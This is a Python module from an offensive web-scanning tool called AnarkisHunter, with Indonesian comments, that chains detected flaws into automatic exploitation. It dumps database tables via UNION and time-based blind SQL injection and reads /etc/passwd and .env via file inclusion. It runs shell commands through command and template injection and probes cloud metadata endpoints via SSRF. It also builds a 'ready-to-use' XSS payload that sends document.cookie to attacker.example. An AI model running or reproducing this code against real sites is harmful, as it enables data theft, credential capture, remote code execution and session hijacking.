"""
AnarkisHunter — modules/core/chain.py
======================================
Auto-Chain Exploitation: dari temuan deteksi → langsung buktikan & ambil data.

Aturan aman:
  - Hanya 1 temuan per tipe yang di-chain (tidak membanjiri target).
  - SQLi  → UNION ekstraksi database/tabel/kolom + sample data (maks 3 tabel, 20 baris)
  - LFI   → baca file sensitif (passwd, .env, config)
  - CMDI  → eksekusi 'id; whoami; uname -a'
  - SSTI  → RCE lewat template
  - SSRF  → cek metadata cloud (169.254.169.254 / metadata.google.internal)
  - Redirect → konfirmasi Location header

Output:
  chains: list of dict {type, url, param, summary, evidence}
  chain_findings: list[ScanResult] dengan module 'chain_<type>' berisi bukti.
"""

import re
from typing import Dict, List, Optional, Tuple
from urllib.parse import parse_qsl, urlencode, urlparse, urlunparse

from modules.utils.utils_request import HTTPClient, normalize_url
from modules.utils.report import ScanResult

_QUOTED_PARAM_RE = re.compile(r"""(?:on|parameter|field)\s+['"]([^'"]+)['"]""", re.I)


def extract_param(finding, url: str) -> Optional[str]:
    m = _QUOTED_PARAM_RE.search(getattr(finding, "title", "") or "")
    if m:
        return m.group(1)
    pairs = parse_qsl(urlparse(url).query, keep_blank_values=True)
    return pairs[0][0] if pairs else None


def clean_url(url: str, param: Optional[str] = None, value: str = "1") -> str:
    """URL bersih tanpa payload injeksi (nilai parameter di-reset)."""
    p = urlparse(url)
    q = dict(parse_qsl(p.query, keep_blank_values=True))
    if not q:
        return url
    if param and param in q:
        q[param] = value
    else:
        for k in q:
            q[k] = value
    return urlunparse(p._replace(query=urlencode(q)))


def _match(findings, module_names: Tuple[str, ...], title_keywords: Tuple[str, ...]) -> List:
    out = []
    for f in findings:
        mod = (getattr(f, "module", "") or "").lower()
        title = (getattr(f, "title", "") or "").lower()
        if any(m in mod for m in module_names) or any(k in title for k in title_keywords):
            if not mod.startswith("chain_"):
                out.append(f)
    return out


def _chain_sqli(f, timeout, proxy, cookies, verbose) -> Tuple[Optional[ScanResult], Optional[Dict]]:
    url, param = f.url, extract_param(f, f.url)
    target = clean_url(url, param, "1")
    from modules.exploit.exploit_sqli import run_sqli_exploit
    res = run_sqli_exploit(target, dump_tables=True, proxy=proxy, cookies=cookies, timeout=timeout) or {}
    if not res.get("vulnerable"):
        return None, None
    inj_type = str(res.get("injection_type") or "")
    db = res.get("database")
    tables = res.get("tables") or []
    data = res.get("data") or {}
    cols = res.get("columns") or {}

    # Blind / time-based: UNION tidak mengembalikan data → ekstrak nama DB via delay
    if not db and not tables and not data and any(k in inj_type.lower() for k in ("time", "blind")):
        try:
            from modules.exploit.exploit_sqli import blind_extract_database
            blind_db = blind_extract_database(
                target, param=res.get("param") or param, proxy=proxy, cookies=cookies,
                timeout=max(timeout, 10), sleep_sec=0.8, max_chars=8,
            )
        except Exception:
            blind_db = None
        if blind_db:
            evidence = (f"[Time-based blind] {inj_type}\n"
                        f"database() diekstrak: '{blind_db}' (binary search via SLEEP)")
            finding = ScanResult(
                title=f"Auto-Chain SQLi (blind): database '{blind_db}' diekstrak",
                severity="CRITICAL",
                description=(f"SQLi blind/time-based pada parameter '{res.get('param') or param}' "
                             f"diekstrak tanpa UNION; nama database: '{blind_db}'."),
                url=target,
                evidence=evidence[:1500],
                payload="' AND IF((ASCII(SUBSTR(database(),pos,1))>mid),SLEEP(0.8),0)-- -",
                owasp="A03",
                module="chain_sqli_blind",
                confidence=90,
            )
            chain = {"type": "sqli_blind", "url": target, "param": res.get("param") or param,
                     "summary": f"time-based blind → database={blind_db}", "evidence": evidence[:1000]}
            return finding, chain
        return None, None

    if not db and not tables and not data:
        return None, None  # belum ada data yang benar-benar terambil
    lines = [f"Database: {db or '?'}"]
    if tables:
        lines.append("Tables: " + ", ".join(tables[:10]))
    for tbl, rows in list(data.items())[:3]:
        lines.append(f"Data {tbl} ({len(rows)} baris):")
        for row in rows[:5]:
            lines.append(f"  - {row[:200]}")
    evidence = "\n".join(lines)
    summary = f"database={db or '?'}, tables={len(tables)}, dumped_tables={len(data)}"
    finding = ScanResult(
        title=f"Auto-Chain SQLi: data berhasil diekstrak (db '{db or '?'}')",
        severity="CRITICAL",
        description=(
            f"SQLi pada parameter '{res.get('param') or param}' dieksploitasi otomatis. "
            f"Ditemukan {len(tables)} tabel dan {sum(len(v) for v in data.values())} baris data."
        ),
        url=target,
        evidence=evidence[:1500],
        payload=str(res.get("findings", [{}])[0].payload if res.get("findings") else "UNION SELECT"),
        owasp="A03",
        module="chain_sqli",
        confidence=95,
    )
    chain = {"type": "sqli", "url": target, "param": res.get("param") or param,
             "summary": summary, "evidence": evidence[:1000]}
    return finding, chain


def _chain_lfi(f, timeout, proxy, cookies, verbose) -> Tuple[Optional[ScanResult], Optional[Dict]]:
    url, param = f.url, extract_param(f, f.url)
    target = clean_url(url, param, "about.txt")
    from modules.exploit.exploit_lfi import run_lfi_exploit
    res = run_lfi_exploit(target, param=param, read_files=True, cookies=cookies, timeout=timeout) or {}
    contents = res.get("file_contents") or {}
    if not contents:
        return None, None
    lines = []
    for path, content in list(contents.items())[:6]:
        lines.append(f"--- {path} ---\n{str(content)[:300]}")
    evidence = "\n".join(lines)
    finding = ScanResult(
        title=f"Auto-Chain LFI: {len(contents)} file berhasil dibaca",
        severity="CRITICAL",
        description=f"LFI pada parameter '{param}' dipakai untuk membaca file sensitif di server.",
        url=target,
        evidence=evidence[:1500],
        payload="../../../../etc/passwd",
        owasp="A03",
        module="chain_lfi",
        confidence=95,
    )
    chain = {"type": "lfi", "url": target, "param": param,
             "summary": f"files_read={len(contents)}: {', '.join(list(contents)[:5])}",
             "evidence": evidence[:1000]}
    return finding, chain


def _chain_cmdi(f, timeout, proxy, cookies, verbose) -> Tuple[Optional[ScanResult], Optional[Dict]]:
    url, param = f.url, extract_param(f, f.url)
    target = clean_url(url, param, "localhost")
    from modules.exploit.exploit_cmdi import run_cmdi_exploit
    res = run_cmdi_exploit(target, param=param, command="id; whoami; uname -a",
                           cookies=cookies, timeout=timeout) or {}
    cmd_results = res.get("command_results") or []
    if not cmd_results:
        return None, None
    lines = []
    for r in cmd_results:
        lines.append(f"$ {r.get('command')}\n{r.get('output', '')[:500]}")
    evidence = "\n".join(lines)
    finding = ScanResult(
        title="Auto-Chain Command Injection: perintah shell tereksekusi",
        severity="CRITICAL",
        description=f"Command Injection pada parameter '{param}' berhasil menjalankan perintah OS.",
        url=target,
        evidence=evidence[:1500],
        payload=str(cmd_results[0].get("command", "id")),
        owasp="A03",
        module="chain_cmdi",
        confidence=95,
    )
    chain = {"type": "cmdi", "url": target, "param": param,
             "summary": "command executed: id; whoami; uname -a",
             "evidence": evidence[:1000]}
    return finding, chain


def _chain_ssti(f, timeout, proxy, cookies, verbose) -> Tuple[Optional[ScanResult], Optional[Dict]]:
    url, param = f.url, extract_param(f, f.url)
    target = clean_url(url, param, "hello")
    from modules.exploit.exploit_ssti import run_ssti_exploit
    res = run_ssti_exploit(target, param=param, try_rce=True, cookies=cookies, timeout=timeout) or {}
    rce = res.get("rce_results") or []
    if not rce:
        return None, None
    lines = [f"$ {r.get('command', r.get('payload', ''))}\n{str(r.get('command_output', ''))[:500]}"
             for r in rce]
    evidence = "\n".join(lines)
    finding = ScanResult(
        title="Auto-Chain SSTI: template dieksekusi hingga RCE",
        severity="CRITICAL",
        description=f"SSTI pada parameter '{param}' berhasil dieksploitasi untuk eksekusi perintah.",
        url=target,
        evidence=evidence[:1500],
        payload=str(rce[0].get("payload", "{{7*7}}")),
        owasp="A03",
        module="chain_ssti",
        confidence=95,
    )
    chain = {"type": "ssti", "url": target, "param": param,
             "summary": "SSTI RCE confirmed", "evidence": evidence[:1000]}
    return finding, chain


# (label, url internal, header tambahan) — metadata cloud utama + file lokal
_SSRF_TARGETS = [
    ("AWS/OpenStack metadata", "http://169.254.169.254/latest/meta-data/", {}),
    ("GCP metadata", "http://metadata.google.internal/computeMetadata/v1/", {"Metadata-Flavor": "Google"}),
    ("Azure IMDS", "http://169.254.169.254/metadata/instance?api-version=2021-02-01", {"Metadata": "true"}),
    ("DigitalOcean metadata", "http://169.254.169.254/metadata/v1/", {}),
    ("Alibaba metadata", "http://100.100.100.200/latest/meta-data/", {}),
    ("localhost HTTP", "http://127.0.0.1/", {}),
    ("file lokal", "file:///etc/passwd", {}),
]
_SSRF_INDICATORS = (
    "ami-id", "instance-id", "instanceid", "security-credentials", "computeMetadata",
    "droplet_id", "metadata", "root:x:0:0", "localhost", "server", "hostname",
)


def _chain_ssrf(f, timeout, proxy, cookies, verbose) -> Tuple[Optional[ScanResult], Optional[Dict]]:
    url, param = f.url, extract_param(f, f.url)
    if not param:
        return None, None
    parsed = urlparse(url)
    q = dict(parse_qsl(parsed.query, keep_blank_values=True))
    headers = {"Cookie": cookies} if cookies else {}
    lines = []
    try:
        with HTTPClient(timeout=timeout, proxy=proxy, headers=headers) as client:
            for label, internal, extra_hdrs in _SSRF_TARGETS:
                q2 = dict(q)
                q2[param] = internal
                test_url = urlunparse(parsed._replace(query=urlencode(q2)))
                resp = client.get(test_url, headers=extra_hdrs or None)
                if not resp or not resp.text:
                    continue
                low = resp.text.lower()
                hit = next((ind for ind in _SSRF_INDICATORS if ind.lower() in low), None)
                if hit and len(resp.text.strip()) > 0 and len(resp.text.strip()) < 100000:
                    lines.append(f"[{label}] {internal} → indikator '{hit}' ditemukan")
                    lines.append(resp.text.strip()[:300])
                    break
    except Exception:
        pass
    if not lines:
        return None, None
    evidence = "\n".join(lines)
    finding = ScanResult(
        title="Auto-Chain SSRF: respons internal/metadata terbaca",
        severity="HIGH",
        description=f"Parameter '{param}' dapat dipaksa mengakses resource internal lewat SSRF.",
        url=url,
        evidence=evidence[:1500],
        payload=_SSRF_TARGETS[0][1],
        owasp="A10",
        module="chain_ssrf",
        confidence=90,
    )
    chain = {"type": "ssrf", "url": url, "param": param,
             "summary": lines[0], "evidence": evidence[:1000]}
    return finding, chain


def _chain_redirect(f, timeout, proxy, cookies, verbose) -> Tuple[Optional[ScanResult], Optional[Dict]]:
    payload_url = f.url or ""
    if not payload_url:
        return None, None
    headers = {"Cookie": cookies} if cookies else {}
    try:
        with HTTPClient(timeout=timeout, proxy=proxy, headers=headers, follow_redirects=False) as client:
            resp = client.get(payload_url)
        loc = (resp.headers.get("location", "") if resp else "") or ""
        if not loc:
            return None, None
        if not any(x in loc.lower() for x in ("evil", "//", "javascript:", "data:", "http")):
            return None, None
    except Exception:
        return None, None
    evidence = f"HTTP {resp.status_code} → Location: {loc}"
    low_url = payload_url.lower()
    param = extract_param(f, payload_url)
    is_oauth = (
        param in ("redirect_uri", "redirect_url", "callback", "return_uri")
        and any(k in low_url for k in ("client_id=", "response_type=", "oauth", "/authorize", "/auth"))
    ) or ("redirect_uri" in low_url and any(k in low_url for k in ("client_id=", "response_type=")))
    if is_oauth:
        finding = ScanResult(
            title="Auto-Chain OAuth: redirect_uri menerima domain eksternal",
            severity="HIGH",
            description=("Parameter redirect_uri pada flow OAuth mengarahkan ke URL eksternal — "
                         "berpotensi mencuri authorization code / token."),
            url=payload_url,
            evidence=evidence + "\n[OAuth] redirect_uri eksternal diterima (Location header)",
            payload=str(f.payload or loc),
            owasp="A01",
            module="chain_oauth_redirect",
            confidence=92,
        )
        chain = {"type": "oauth_redirect", "url": payload_url, "param": param,
                 "summary": f"OAuth redirect_uri → {loc}", "evidence": evidence}
        return finding, chain
    finding = ScanResult(
        title="Auto-Chain Open Redirect: redirect eksternal terkonfirmasi",
        severity="MEDIUM",
        description="Parameter redirect mengarahkan korban ke domain/URL eksternal (bukti Location header).",
        url=payload_url,
        evidence=evidence,
        payload=str(f.payload or loc),
        owasp="A01",
        module="chain_redirect",
        confidence=90,
    )
    chain = {"type": "redirect", "url": payload_url, "param": param,
             "summary": f"redirect → {loc}", "evidence": evidence}
    return finding, chain


def _chain_xss(f, timeout, proxy, cookies, verbose) -> Tuple[Optional[ScanResult], Optional[Dict]]:
    """Konfirmasi refleksi payload XSS + cek cookie sesi yang bisa dicuri JS."""
    payload = getattr(f, "payload", "") or ""
    url = getattr(f, "url", "") or ""
    if not payload or not url.startswith("http"):
        return None, None
    param = extract_param(f, url)
    test_url = url
    if payload not in url and param:
        test_url = clean_url(url, param, payload)
    headers = {"Cookie": cookies} if cookies else {}
    try:
        with HTTPClient(timeout=timeout, headers=headers, proxy=proxy) as client:
            resp = client.get(test_url)
    except Exception:
        return None, None
    if not resp or not resp.text:
        return None, None
    reflected = payload in resp.text
    if not reflected and test_url != url:
        test_url = url
        try:
            with HTTPClient(timeout=timeout, headers=headers, proxy=proxy) as client:
                resp = client.get(test_url)
            reflected = bool(resp and payload in (resp.text or ""))
        except Exception:
            reflected = False
    if not reflected:
        return None, None

    # Cookie sesi yang tidak HttpOnly dapat dibaca lewat document.cookie
    set_cookie = resp.headers.get("set-cookie", "") or ""
    exposed = []
    if set_cookie:
        for part in set_cookie.split(","):
            kv = part.strip().split(";")[0]
            name = kv.split("=", 1)[0].strip() if "=" in kv else ""
            if name and "httponly" not in part.lower():
                exposed.append(name)
    exfil = "<script>new Image().src='//attacker.example/?c='+encodeURIComponent(document.cookie)</script>"
    lines = [
        f"Payload terkonfirmasi reflected di respons (HTTP {resp.status_code}, {len(resp.text)} bytes)",
        f"Payload: {payload[:160]}",
        f"Payload exfil siap pakai: {exfil}",
    ]
    if exposed:
        lines.append(f"Cookie non-HttpOnly (bisa dicuri via document.cookie): {', '.join(exposed)}")
    elif set_cookie:
        lines.append("Cookie sesi HttpOnly — eksekusi JS tetap bisa melakukan aksi atas nama korban (CSRF/API).")
    else:
        lines.append("Tidak ada Set-Cookie di respons ini; cek cookie sesi korban di browser.")
    evidence = "\n".join(lines)
    finding = ScanResult(
        title="Auto-Chain XSS: payload terkonfirmasi (siap exfil cookie/sesi)",
        severity="HIGH",
        description=(f"Reflected XSS pada parameter '{param}' terkonfirmasi ulang; "
                     "payload exfiltrasi cookie siap dipakai."),
        url=test_url,
        evidence=evidence[:1500],
        payload=exfil,
        owasp="A03",
        module="chain_xss",
        confidence=92,
    )
    chain = {"type": "xss", "url": test_url, "param": param,
             "summary": "reflected + exfil payload siap" + (f"; cookie non-HttpOnly: {', '.join(exposed)}" if exposed else ""),
             "evidence": evidence[:1000]}
    return finding, chain


_CHAINERS = [
    (("vuln_sqli", "exploit_sqli", "auto_forms", "auto_json"), ("sql",), _chain_sqli),
    (("vuln_lfi", "exploit_lfi"), ("local file inclusion", "lfi", "path traversal"), _chain_lfi),
    (("vuln_cmdi", "exploit_cmdi", "auto_forms", "auto_json"), ("command injection", "cmdi"), _chain_cmdi),
    (("vuln_ssti", "exploit_ssti"), ("template injection", "ssti"), _chain_ssti),
    (("vuln_ssrf",), ("ssrf",), _chain_ssrf),
    (("vuln_redirect",), ("open redirect", "redirect"), _chain_redirect),
    (("vuln_xss",), ("reflected xss", "xss"), _chain_xss),
]


def run_chain_exploits(findings: List, timeout: int = 10, proxy: Optional[str] = None,
                       cookies: Optional[str] = None, verbose: bool = False,
                       on_progress=None) -> Tuple[List[ScanResult], List[Dict]]:
    """Jalankan auto-chain untuk temuan yang ada. Mengembalikan (findings, chains)."""
    chain_findings: List[ScanResult] = []
    chains: List[Dict] = []
    used_types = set()

    for modules, keywords, fn in _CHAINERS:
        if any(t in used_types for t in keywords[:1]):
            continue
        candidates = _match(findings, modules, keywords)
        for f in candidates:
            # auto_forms POST SQLi tidak punya URL GET ber-parameter → skip
            if "auto_forms" in (getattr(f, "module", "") or "") and not urlparse(f.url or "").query:
                continue
            if not (getattr(f, "url", "") or "").startswith("http"):
                continue
            try:
                if on_progress:
                    on_progress(f"chain {fn.__name__.replace('_chain_', '')}: {f.url[:80]}")
                cf, cd = fn(f, timeout, proxy, cookies, verbose)
            except Exception:
                cf, cd = None, None
            if cf is not None:
                chain_findings.append(cf)
                if cd:
                    chains.append(cd)
                used_types.update(keywords)
                break  # satu bukti per tipe sudah cukup

    return chain_findings, chains
